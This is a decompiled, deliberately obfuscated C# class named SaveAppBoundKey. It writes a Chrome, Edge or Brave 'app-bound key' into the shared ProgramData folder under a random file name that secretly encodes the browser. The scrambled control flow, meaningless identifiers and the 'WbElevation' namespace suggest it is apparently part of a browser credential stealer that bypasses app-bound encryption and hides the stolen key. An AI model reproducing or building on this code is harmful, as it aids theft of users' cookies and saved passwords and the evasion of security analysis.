using System;
using System.IO;
using iJGS0KSKPRob5vBdXYQ;
using kmDVaHMryI7Iud0MWO7;

namespace WbElevation.Miium20Version;

public static class SaveAppBoundKey
{
	private static readonly Random tEIuu0CUyK;

	private static SaveAppBoundKey qNwQuujLMxpSNRqdRm2;

	public static void SaveKeyToProgramData(byte[] appBoundKey, string browserType)
	{
		object path = BF6U7mjUofdWv1sOYUF(Environment.SpecialFolder.CommonApplicationData);
		string path2 = (string)CBrcoSjBghYXke1q62o(browserType);
		File.WriteAllBytes(Path.Combine((string)path, path2), appBoundKey);
	}

	private static string ogXuZLmbER(string P_0)
	{
		int num = 8;
		string text2 = default(string);
		char[] array = default(char[]);
		int num3 = default(int);
		string text = default(string);
		int num5 = default(int);
		string[] array3 = default(string[]);
		bool flag = default(bool);
		string[] array2 = default(string[]);
		int num4 = default(int);
		int num6 = default(int);
		string text3 = default(string);
		while (true)
		{
			int num2 = num;
			while (true)
			{
				switch (num2)
				{
				case 8:
					text2 = (string)u60yHOjj1aD8vrX8XXx(P_0);
					num2 = 6;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_fe52ee7aad7d402b973614472030210b == 0)
					{
						num2 = 7;
					}
					continue;
				case 15:
					array[num3] = 'w';
					goto default;
				case 12:
					return text;
				case 24:
					num5 = 0;
					num = 11;
					break;
				default:
					text = new string(array);
					num2 = 12;
					continue;
				case 5:
				case 10:
					array3 = new string[2] { "ed", "bw" };
					num2 = 16;
					continue;
				case 6:
					flag = true;
					num2 = 2;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_d82f76cc7f65446ba4ea176f812ac2c5 == 0)
					{
						num2 = 2;
					}
					continue;
				case 11:
				{
					if (num5 >= array2.Length)
					{
						goto case 2;
					}
					string text4 = array2[num5];
					if (aqcWVtjrEX978CF1GMc(u60yHOjj1aD8vrX8XXx(text), text4))
					{
						num2 = 6;
						continue;
					}
					goto case 14;
				}
				case 14:
					num5++;
					goto case 11;
				case 20:
					array3 = new string[2] { "gg", "bw" };
					num = 18;
					break;
				case 21:
					num4 = 0;
					goto case 1;
				case 7:
					if (tj4eVbjYAoqRlV0YkLs(text2, "chrome"))
					{
						num2 = 5;
						continue;
					}
					if (text2 == "edge")
					{
						goto case 20;
					}
					if (text2 == "brave")
					{
						array3 = new string[2] { "gg", "ed" };
						goto case 16;
					}
					num2 = 22;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_41e44edf6ce64e0eb8cbad8566262841 == 0)
					{
						num2 = 5;
					}
					continue;
				case 3:
					array[num3] = 'g';
					num2 = 17;
					continue;
				case 2:
					if (!flag)
					{
						num3 = tEIuu0CUyK.Next(2, Math.Min(6, num6));
						if (!(text2 == "chrome"))
						{
							if (!tj4eVbjYAoqRlV0YkLs(text2, "edge"))
							{
								num2 = 13;
								continue;
							}
							array[num3 - 1] = 'e';
							num2 = 9;
						}
						else
						{
							array[num3 - 1] = 'g';
							num2 = 3;
						}
					}
					else
					{
						num2 = 19;
					}
					continue;
				case 1:
					if (num4 >= num6)
					{
						num2 = 18;
						if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_670e789375a6460ea74bb17ecb5fbcdb == 0)
						{
							num2 = 23;
						}
						continue;
					}
					goto case 25;
				case 22:
				case 26:
					throw new ArgumentException("Unsupported browser type: " + P_0);
				case 16:
				case 18:
				case 19:
					num6 = fnUYIxjfn4uHxqusMjR(tEIuu0CUyK, 6, 13);
					array = new char[num6];
					num2 = 4;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_89c7070af56a4aa08a61eabe6a1d6035 != 0)
					{
						num2 = 1;
					}
					continue;
				case 4:
					text3 = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
					num2 = 21;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_fe52ee7aad7d402b973614472030210b != 0)
					{
						num2 = 2;
					}
					continue;
				case 9:
					array[num3] = 'd';
					goto default;
				case 13:
					if (tj4eVbjYAoqRlV0YkLs(text2, "brave"))
					{
						array[num3 - 1] = 'b';
						num2 = 11;
						if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_1cf707a306354b369d4e8615759843cd == 0)
						{
							num2 = 15;
						}
					}
					else
					{
						num2 = 0;
						if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_1993f40a493941008e506d6c636c328a == 0)
						{
							num2 = 0;
						}
					}
					continue;
				case 25:
					array[num4] = text3[tEIuu0CUyK.Next(nwejj4j3EZwZW3Mig03(text3))];
					num4++;
					num2 = 1;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_22734a47d83541139171e7dc76c8ba33 == 0)
					{
						num2 = 0;
					}
					continue;
				case 23:
					text = new string(array);
					flag = false;
					array2 = array3;
					num2 = 24;
					continue;
				}
				break;
			}
		}
	}

	static SaveAppBoundKey()
	{
		jrtxoAM3Ka8sl6FpDcw.VABMchanGb();
		XU91ICSMIUXLwtJ44QM.xR0PMLbeVc();
		int num = 0;
		if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_4e5b2f2d2a2647f08b802ae3025c54f8 != 0)
		{
			num = 0;
		}
		switch (num)
		{
		}
		tEIuu0CUyK = new Random();
	}

	internal static object BF6U7mjUofdWv1sOYUF(Environment.SpecialFolder P_0)
	{
		return Environment.GetFolderPath(P_0);
	}

	internal static object CBrcoSjBghYXke1q62o(object P_0)
	{
		return ogXuZLmbER((string)P_0);
	}

	internal static bool R3vDksjGyIZTCOOqttI()
	{
		return qNwQuujLMxpSNRqdRm2 == null;
	}

	internal static SaveAppBoundKey EZ11YkjpyuqgBqh3rvT()
	{
		return qNwQuujLMxpSNRqdRm2;
	}

	internal static object u60yHOjj1aD8vrX8XXx(object P_0)
	{
		return ((string)P_0).ToLower();
	}

	internal static bool tj4eVbjYAoqRlV0YkLs(object P_0, object P_1)
	{
		return (string?)P_0 == (string?)P_1;
	}

	internal static int fnUYIxjfn4uHxqusMjR(object P_0, int P_1, int P_2)
	{
		return ((Random)P_0).Next(P_1, P_2);
	}

	internal static int nwejj4j3EZwZW3Mig03(object P_0)
	{
		return ((string)P_0).Length;
	}

	internal static bool aqcWVtjrEX978CF1GMc(object P_0, object P_1)
	{
		return ((string)P_0).Contains((string)P_1);
	}
}
